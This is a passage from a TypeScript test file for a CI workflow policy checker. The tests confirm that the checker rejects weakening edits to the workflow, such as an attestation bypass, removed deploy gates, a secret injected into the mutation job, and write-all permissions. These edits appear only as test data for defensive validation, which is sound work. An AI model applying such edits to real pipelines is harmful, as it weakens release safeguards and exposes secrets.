    ['save on PR', "if: github.ref == 'refs/heads/main' && (github.event_name", "if: github.ref != '' && (github.event_name"],
    ['save after failure', "if: github.ref == 'refs/heads/main' && (github.event_name", "if: always() && github.ref == 'refs/heads/main' && (github.event_name"],
    ['no schedule', "  schedule:\n    - cron: '0 6 * * 0'\n", ''],
    ['no manual run', '  workflow_dispatch:\n', ''],
    ['unrestricted pushes', '  push:\n    branches: [main]\n', '  push:\n'],
    ['other branch pushes', '  push:\n    branches: [main]\n', '  push:\n    branches: [main, feature]\n'],
    ['push filter', '  push:\n', '  push:\n    paths: [packages/safety/**]\n'],
    ['attestation bypass', 'needs: [verify, mutation, build, e2e-fake-serial]\n', 'needs: [verify, build, e2e-fake-serial]\n'],
    ['timeout removed', '    timeout-minutes: 360\n', ''],
  ])('rejects %s', (_label, from, to) => {
    expect(rules(mutate(CI, from, to))).toContain('mutation-job');
  });

  it.each(['deploy-staging', 'deploy-production'])('%s explicitly waits for mutation', name => {
    const job = readJobs(readLines(CI)).find(j => j.name === name);
    const needs = job?.lines.find(l => l.text.startsWith('needs:'))?.text ?? '';
    expect(needs).toContain('mutation');
    expect(rules(mutate(CI, needs, needs.replace('mutation, ', '')))).toContain('deploy-gate');
  });

  it.each(['schedule', 'workflow_dispatch'])('never deploys or attests on %s', event => {
    for (const job of readJobs(readLines(CI)).filter(j => [...DEPLOY_JOBS, 'attest'].includes(j.name))) {
      const condition = job.lines.find(l => l.indent === 4 && l.text.startsWith('if:'))?.text.slice(3).trim() ?? '';
      const terms = parseConjunction(condition);
      expect(terms).toBeDefined();
      expect(evaluateConjunction(terms ?? [], { 'github.event_name': event, 'github.ref': 'refs/heads/main', 'vars.RUN_DEPLOY_ENABLED': 'true' })).toBe(false);
    }
  });

  it('cannot introduce a secret or write permission to mutation', () => {
    expect(rules(mutate(CI, '    name: mutation\n', '    name: mutation\n    env:\n      TOKEN: ${{ secrets.ANY }}\n'))).toContain('secret-outside-deploy');
    expect(rules(mutate(CI, '    name: mutation\n', '    name: mutation\n    permissions: write-all\n'))).toContain('write-permission');
  });
});
